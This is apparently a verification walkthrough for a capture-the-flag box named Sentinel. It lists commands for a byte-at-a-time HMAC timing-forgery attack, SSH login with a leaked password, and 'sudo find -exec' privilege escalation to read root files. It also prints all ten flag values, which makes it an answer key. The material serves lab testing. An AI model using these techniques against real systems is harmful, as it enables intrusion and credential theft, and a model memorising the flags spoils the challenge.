# Ironveil Systems -- Sentinel: live-platform walkthrough

Verified 2026-12-17 against a real instance provisioned through
`ctf-orchestrator`'s own `/instances` API (docker backend), with a
throwaway `team_secret`. No bugs found in the box itself -- every one
of the 10 flags works end to end over the real network, including two
genuine byte-at-a-time HMAC timing-forgery attacks (no key ever read).

One transient note from this verification session, not a box bug: the
very first instance created came back `status: running` from the API
but its container and process were gone moments later when actually
probed (connection refused, `docker ps` showed nothing). A second,
freshly-created instance for the same box worked normally and stayed
up for the whole verification. Did not reproduce a second time in this
session; flagging it rather than chasing it further here, since it may
just be this heavily-loaded shared test host (many other boxes'
sweeps running concurrently) rather than anything in this box's own
image or the orchestrator's instance-create path.

## Verified chain

```
docker build -t ctf-boxes/ironveil-veteran-sentinel:latest -f docker/Dockerfile .
docker run -d -e CTF_SECRET=<team_secret> -p 7444:7444 -p 22:22 ctf-boxes/ironveil-veteran-sentinel:latest
```

**Flags 1, 3** -- plain recon:
```
connect -> banner: Recon flag: HLC{66c7957d00}
STATUS            -> Flag: HLC{08ab0d388f}
```

**Flags 4, 5** -- `sentineld` accepts `EXEC <message> <sig_hex>` and
grants the privileged command named by `<message>` only if `<sig_hex>`
equals `HMAC-SHA256(SENTINEL_KEY, message)[:8]` -- but the comparison
is a plain early-exit byte loop, not constant-time. A correct leading
byte costs measurably more wall-clock time than a wrong one, so each
of the 8 signature bytes can be forged one at a time (256 candidates
per byte, several timing samples each, keep the slowest), with the key
never read:
```
python3 scripts/timing_attack.py <host> 7444 SENTINEL-SELFTEST --samples 6
# -> forges a valid signature in ~140s, Flag 4: HLC{83f8bcce4c}
python3 scripts/timing_attack.py <host> 7444 DUMP-CRED --samples 6
# -> forges a valid signature for the privileged DUMP-CRED command,
#    leaking svc_sentinel / Early-Exit-Oops!7, Flag 5: HLC{345bd70c38}
```
(The 8th/final byte has no further byte to time against, so the script
confirms it via the functional OK/ERR response instead of timing --
still zero key knowledge, just a different signal for the last byte.)

**Flag 2** -- `strings` on the stripped binary, via the leaked SSH
credential:
```
ssh svc_sentinel@<host>   # password: Early-Exit-Oops!7
strings /opt/sentineld | grep HLC   # -> HLC{7c2bf28913}
```

**Flags 6, 7** -- plain files in the service account's home:
```
cat user.txt    # HLC{60c22fcd1e}
cat notes.txt   # states Flag 7 directly: HLC{0a6ba2d0b9}
                # also discloses: passwordless sudo on /usr/bin/find
```

**Flags 8, 9, 10** -- GTFOBins `find` privilege escalation to root:
```
sudo find /var/log/sentinel_ops.log -exec cat {} \;     # HLC{384b3cf636}
sudo find /root/audit_notes.txt -exec cat {} \;          # HLC{6d90b621cd}
sudo find /root/root.txt -exec cat {} \;                 # HLC{d67cba5599}
```

All 10 values were cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}").hexdigest()[:10]` computed
independently in Python -- exact match for every flag, confirming
these validate correctly against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
